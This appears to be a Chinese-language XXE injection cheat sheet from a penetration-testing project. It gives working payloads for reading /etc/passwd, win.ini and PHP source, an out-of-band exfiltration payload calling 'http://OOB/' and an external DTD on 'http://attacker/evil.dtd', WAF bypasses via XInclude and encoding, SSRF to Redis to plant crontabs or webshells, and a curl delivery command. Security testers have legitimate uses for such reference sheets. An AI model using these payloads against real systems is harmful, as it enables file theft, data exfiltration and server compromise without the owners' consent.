# XXE（XML 外部实体注入）

## 1. 检测入口
- 请求头 `Content-Type: application/xml` / `text/xml` 的接口：SOAP、RSS、SVG 上传、SAML、docx/xlsx 解析、配置导入。
- 参数：`?xml=...`、`?data=<xml>`，或 JSON 中 `{"xml":"<!DOCTYPE ...>"}`。

## 2. 基础 payload
```
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>
```
Windows：
`<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">`

判据：响应含 `root:x:0:0:` 或 `[fonts]` / `[extensions]`。

## 3. 参数实体 / OOB（无回显）
```
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://OOB/?x=%file;'>">
  %eval; %exfil;
]>
<root/>
```
或外部 DTD：`<!ENTITY % dtd SYSTEM "http://attacker/evil.dtd"> %dtd;`，evil.dtd 内定义 `%file` 与回连。

判据：OOB 收到 DNS/HTTP 请求且参数含文件内容（需 URL 编码）。

## 4. 读文件变体与绕法
- PHP 过滤器读源码（base64）：
  `<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/index.php">`
- 读取目录：`file:///etc/`（可能返回目录列表错误）。
- 黑名单过滤 `SYSTEM`：大小写不改 → 用参数实体、PUBLIC 标识符、XInclude：
  `<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" href="file:///etc/passwd" parse="text"/>`
- UTF-7/16 编码变形绕过 WAF；`file://localhost/etc/passwd`。
- SSRF 经 XXE：`http://127.0.0.1:6379/` 等。

## 5. 进阶利用
- SSRF + gopher 未授权 Redis 写 crontab / webshell；
- 触发 Expect:// 仅 PHP 且 expect 扩展启用：`expect://id`；
- DoS（billion laughs）仅作验证不用于破坏目标。

## 6. 命令与验证
- `curl -s -X POST http://target/api/xml -H 'Content-Type: application/xml' --data-binary @xxe.xml`
- 判据：响应包含目标文件内容 / 错误信息含实体解析提示 / OOB 日志命中。
- 工具：本项目 `nv_attack tool=xxe args=["http://target/api/xml","--json"]`。
